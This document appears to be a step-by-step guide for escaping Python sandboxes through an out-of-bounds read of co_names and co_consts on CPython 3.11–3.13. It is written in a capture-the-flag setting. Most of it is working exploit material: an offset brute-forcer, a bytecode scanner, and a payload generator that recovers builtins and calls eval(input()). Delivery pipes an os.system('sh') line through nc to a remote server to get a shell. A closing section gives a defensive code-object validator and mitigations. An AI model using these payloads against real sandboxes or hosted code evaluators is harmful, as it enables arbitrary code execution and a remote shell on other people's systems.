## Python Sandbox Escape via co_names / co_consts Out-of-Bounds Read

### When to use

Target is a Python sandbox that compiles one expression and evaluates it with `co_consts` and `co_names` replaced by empty tuples, or otherwise lets you control a code object's byte tables. Requires CPython 3.11–3.13 (behavior is build-specific; verify against the exact interpreter). Useful when the wrapper looks like:

```
source = input('>>> ')
if len(source) > 13337: exit(print(f"
```

...i.e. input is compiled to a code object and the tables are swapped before `eval`.

### Preconditions checklist

| Requirement | Detail |
|---|---|
| Interpreter | CPython 3.11–3.13; verify with `python -V` and `python -c "import sys; print(sys.version)"` |
| Access | Ability to submit source that gets compiled, or direct `co_code` control |
| Tables | `co_names` and/or `co_consts` emptied or truncated relative to operands used |
| Offsets | Recovered per build — probe on the target, never reuse published offsets blindly |
| Length cap | Challenge input limits (e.g. 13337 chars) constrain payload size; use names over constants to shrink payloads |

### Step 1 — Confirm the OOB primitive

1. Compile a list expression so the compiler emits consecutive `LOAD_NAME` operands, then observe behavior when `co_names` is empty:

```
1 0 LOAD_NAME 0 (a)
2 LOAD_NAME 1 (b)
4 LOAD_NAME 2 (c)
6 BUILD_LIST 3
8 RETURN_VALUE
```

2. Replace `co_names` with `()`. The bytecode still carries `LOAD_NAME 2`; an unchecked tuple access returns a pointer outside the tuple instead of raising `IndexError` — depending on the build, this either crashes the interpreter or leaks an adjacent object.

3. Understand the dispatch path (release builds use an unchecked accessor):

```
case TARGET(LOAD_CONST): {
    PREDICTED(LOAD_CONST);
    PyObject *value = GETITEM(consts, oparg);
    Py_INCREF(value);
    PUSH(value);
    FAST_DISPATCH();
}
```

### Step 2 — Map useful name offsets

1. Build a code object with `co_names=()` and a single `LOAD_NAME` at a chosen operand; the returned object is whatever pointer sits at that offset.
2. Use the helper below, which resolves any name key to itself so `eval` does not block the lookup.
3. Brute force across a wide range; interesting offsets in the original challenge environment were above 700, but layout is build-specific.

```
from types import CodeType
from opcode import opmap
from sys import argv

class MockBuiltins(dict):
    def __getitem__(self, k):
        if type(k) == str:
            return k

if __name__ == '__main__':
    n = int(argv[1])

    code = [
        *([opmap['EXTENDED_ARG'], n // 256]
          if n // 256 != 0 else []),
        opmap['LOAD_NAME'], n % 256,
        opmap['RETURN_VALUE'], 0
    ]

    c = CodeType(
        0, 0, 0, 0, 0, 0,
        bytes(code),
        (), (), (), ' ', ' ', 0, b'', ()
    )

    ret = eval(c, {'__builtins__': MockBuiltins()})
    if ret:
        print(f'{n}: {ret}')

# for i in $(seq 0 10000); do python find.py $i ; done
```

### Step 3 — Probe from raw bytecode (3.11+ / 3.12+)

Use when you want to inspect objects directly instead of via high-level source. This helper inserts inline caches according to the target interpreter's dis metadata.

```
import dis, types

def assemble(ops):
    # ops: list of (opname, arg) pairs
    cache = bytes([dis.opmap.get("CACHE", 0), 0])
    out = bytearray()
    for op, arg in ops:
        opc = dis.opmap[op]
        out += bytes([opc, arg])
        # Python >=3.11 inserts per-opcode inline cache entries
        ncache = getattr(dis, "_inline_cache_entries", {}).get(opc, 0)
        out += cache * ncache
    return bytes(out)

# Reuse an existing function's code layout to simplify CodeType construction
base = (lambda: None).__code__

# Example: probe co_consts[i] with LOAD_CONST i and return it
# co_consts/co_names are intentionally empty so LOAD_* goes OOB

def probe_const(i):
    code = assemble([
        ("RESUME", 0),      # 3.11+
        ("LOAD_CONST", i),
        ("RETURN_VALUE", 0),
    ])
    c = base.replace(co_code=code, co_consts=(), co_names=())
    try:
        return eval(c)
    except Exception:
        return None

for idx in range(0, 300):
    obj = probe_const(idx)
    if obj is not None:
        print(idx, type(obj), repr(obj)[:80])
```

Notes for the scanner:

- To probe names instead, swap `LOAD_CONST` for `LOAD_NAME` / `LOAD_GLOBAL` / `LOAD_ATTR` and adjust stack usage and packed operand for the target opcode.
- Use `EXTENDED_ARG` or multiple bytes of arg to reach indexes >255. This helper emits only the low operand byte, so larger indexes require raw byte construction or multiple loads.

### Step 4 — Turn a recovered name into a reachable slot

1. Place the out-of-range lookup in an unreachable branch and reference the same `co_names` slot from a reachable attribute access.
2. If offset 5 yields `__getattribute__`, keep that name at slot 5 while the false branch performs the useful lookup:

```
[a,b,c,d,e,__getattribute__] if [] else [
[].__getattribute__
# you can get the __getattribute__ method of list object now!
]
```

3. The recovered text need not be `__getattribute__`; any identifier serving the payload can occupy the slot.
4. The compiler reuses one `co_names` slot for repeated occurrences of the same name, so the reachable branch can share it:

```
0 BUILD_LIST 0
2 POP_JUMP_IF_FALSE 20
>> 4 LOAD_NAME 0 (a)
>> 6 LOAD_NAME 1 (b)
>> 8 LOAD_NAME 2 (c)
>> 10 LOAD_NAME 3 (d)
>> 12 LOAD_NAME 4 (e)
>> 14 LOAD_NAME 5 (__getattribute__)
16 BUILD_LIST 6
18 RETURN_VALUE
20 BUILD_LIST 0
>> 22 LOAD_ATTR 5 (__getattribute__)
24 BUILD_LIST 1
26 RETURN_VALUE
```

`LOAD_ATTR` also resolves through `co_names`, so the reachable branch reuses that slot.

### Step 5 — Synthesize small integers without constants

Boolean expressions yield 0 and 1; combine them for larger values.

| Value | Expression |
|---|---|
| 0 | `not [[]]` |
| 1 | `not []` |
| 2 | `(not []) + (not [])` |
| n | `(not [])` summed n times, parenthesized |

### Step 6 — Generate the source-level payload

1. Build a pool of unique Unicode identifiers (NFKC-normalized, `isidentifier()`), overwrite specific slots with the recovered names and the variable names you need.
2. Emit the payload: obtain a function's `globals`, recover `builtins`, call `eval(input())`.

```
import sys
import unicodedata

class Generator:
    # get numner
    def __call__(self, num):
        if num == 0:
            return '(not[[]])'
        return '(' + ('(not[])+' * num)[:-1] + ')'

    # get string
    def __getattribute__(self, name):
        try:
            offset = None.__dir__().index(name)
            return f'keys[{self(offset)}]'
        except ValueError:
            offset = None.__class__.__dir__(None.__class__).index(name)
            return f'keys2[{self(offset)}]'

_ = Generator()

names = []
chr_code = 0
for x in range(4700):
    while True:
        chr_code += 1
        char = unicodedata.normalize('NFKC', chr(chr_code))
        if char.isidentifier() and char not in names:
            names.append(char)
            break

offsets = {
    "__delitem__": 2800,
    "__getattribute__": 2850,
    '__dir__': 4693,
    '__repr__': 2128,
}

variables = ('keys', 'keys2', 'None_', 'NoneType',
             'm_repr', 'globals', 'builtins',)

for name, offset in offsets.items():
    names[offset] = name

for i, var in enumerate(variables):
    assert var not in offsets
    names[792 + i] = var

source = f'''[
({",".join(names)}) if [] else [],
None_ := [[]].__delitem__({_(0)}),
keys := None_.__dir__(),
NoneType := None_.__getattribute__({_.__class__}),
keys2 := NoneType.__dir__(NoneType),
get := NoneType.__getattribute__,
m_repr := get(
    get(get([],{_.__class__}),{_.__base__}),
    {_.__subclasses__}
)()[-{_(2)}].__repr__,
globals := get(m_repr, m_repr.__dir__()[{_(6)}]),
builtins := globals[[*globals][{_(7)}]],
builtins[[*builtins][{_(19)}]](
    builtins[[*builtins][{_(28)}]](), builtins
)
]'''.strip().replace('\n', '').replace(' ', '')

print(f"{len(source) = }", file=sys.stderr)
print(source)

# (python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
```

The equivalent hand-written payload (clearer reference semantics):

```
getattr = (None).__getattribute__('__class__').__getattribute__
builtins = getattr(
    getattr(
        getattr(
            [].__getattribute__('__class__'),
            '__base__'),
        '__subclasses__'
    )()[-2],
    '__repr__').__getattribute__('__globals__')['builtins']
builtins['eval'](builtins['input']())
```

Deliver it:

```
(python exp.py; echo '__import__("os").system("sh")'; cat -) | nc challenge.server port
```

### Step 7 — Bytecode-only RCE (co_consts OOB → builtins → eval/input)

Use when the challenge gives direct control over `co_code` while forcing `co_consts=()` and `co_names=()`; avoids source-level tricks and keeps payloads small.

1. `LOAD_CONST` → push the builtins module recovered from an OOB `co_consts` index.
2. Use stack shuffles with `BUILD_TUPLE` / `UNPACK_EX` to peel strings such as `input` / `eval` out of objects living nearby in memory (e.g. method tables).
3. `BINARY_SUBSCR` for `builtins["input"]` / `builtins["eval"]`, `CALL` each, `RETURN_VALUE`.

```
# Build co_code that:
# 1) LOAD_CONST → push builtins module
# 2) Use stack shuffles and BUILD_TUPLE/UNPACK_EX to peel strings like 'input'/'eval'
#    out of objects living nearby in memory (e.g., from method tables),
# 3) BINARY_SUBSCR to do builtins["input"] / builtins["eval"], CALL each, and RETURN_VALUE
# This pattern is the same idea as the high-level exploit above, but expressed in raw bytecode.
```

### Version notes and affected opcodes (Python 3.11–3.13)

| Opcode | Table indexed | Notes |
|---|---|---|
| `LOAD_CONST consti` | `co_consts[consti]` | 3.12+ adds `RETURN_CONST consti`, same table |
| `LOAD_NAME namei` | `co_names[namei]` | Direct index |
| `STORE_NAME`, `DELETE_NAME` | `co_names[namei]` | Direct index |
| `STORE_GLOBAL`, `DELETE_GLOBAL` | `co_names[namei]` | Direct index |
| `IMPORT_NAME`, `IMPORT_FROM` | `co_names[namei]` | Direct index |
| `STORE_ATTR`, `DELETE_ATTR` | `co_names[namei]` | Direct index |
| `LOAD_FROM_DICT_OR_GLOBALS` | `co_names[namei]` | 3.12+ |
| `LOAD_GLOBAL namei` | `co_names[namei >> 1]` | Low bit = NULL/method behavior flag |
| `LOAD_ATTR namei` | `co_names[namei >> 1]` | Low bit = NULL/method behavior flag |
| `LOAD_SUPER_ATTR namei` | `co_names[namei >> 2]` | 3.12+; two flags packed in low bits |

Operational implications:

- Python 3.11+ introduced adaptive/inline caches that add hidden `CACHE` entries between instructions. Handcrafted bytecode must account for those entries when building `co_code`.
- Bytecode layout and recovered offsets are release- and build-specific. Test the technique and every generated payload against the target CPython version before relying on it.

### Defensive validation of code objects

Use when hardening a sandbox that compiles or evaluates untrusted code. CPython does not bounds-check tuple indexes used by bytecode, so validate code objects before execution.

```
import dis

def max_name_index(code):
    max_idx = -1
    direct_name_ops = {
        "LOAD_NAME", "STORE_NAME", "DELETE_NAME", "STORE_GLOBAL", "DELETE_GLOBAL",
        "IMPORT_NAME", "IMPORT_FROM", "STORE_ATTR", "DELETE_ATTR",
        "LOAD_FROM_DICT_OR_GLOBALS",
    }
    for ins in dis.get_instructions(code):
        if ins.opname in direct_name_ops | {"LOAD_ATTR", "LOAD_GLOBAL", "LOAD_SUPER_ATTR"}:
            namei = ins.arg or 0
            # 3.11+: LOAD_ATTR/LOAD_GLOBAL pack one flag; LOAD_SUPER_ATTR packs two.
            if ins.opname in {"LOAD_ATTR", "LOAD_GLOBAL"}:
                namei >>= 1
            elif ins.opname == "LOAD_SUPER_ATTR":
                namei >>= 2
            max_idx = max(max_idx, namei)
    return max_idx

def max_const_index(code):
    return max([ins.arg for ins in dis.get_instructions(code)
                if ins.opname in {"LOAD_CONST", "RETURN_CONST"}] + [-1])

def validate_code_object(code: type((lambda:0).__code__)):
    if max_const_index(code) >= len(code.co_consts):
        raise ValueError("Bytecode refers to const index beyond co_consts length")
    if max_name_index(code) >= len(code.co_names):
        raise ValueError("Bytecode refers to name index beyond co_names length")

# Example use in a sandbox:
# src = input(); c = compile(src, ' ', 'exec')
# c = c.replace(co_consts=(), co_names=()) # if you really need this, validate first
# validate_code_object(c)
# eval(c, {'__builtins__': {}})
```

Additional mitigations:

- Do not allow arbitrary `CodeType.replace(...)` on untrusted input, or apply strict structural checks on the resulting code object.
- Run untrusted code in a separate process with OS-level sandboxing (seccomp, job objects, containers) rather than relying on CPython semantics.

### Quick reference — attack sequence

| # | Action | Tooling |
|---|---|---|
| 1 | Confirm wrapper compiles input and empties `co_consts`/`co_names` | source review |
| 2 | Probe `co_names` offsets for useful identifiers | `find.py` helper, offset sweep |
| 3 | Probe `co_consts` offsets for the builtins module | bytecode scanner with `LOAD_CONST` |
| 4 | Park recovered name in a reachable `co_names` slot, unreachable branch does the OOB load | source-level payload |
| 5 | Reach `globals` → `builtins` → `eval(input())` | generated or hand-written payload |
| 6 | Deliver shell | `nc challenge.server port` with piped stdin |
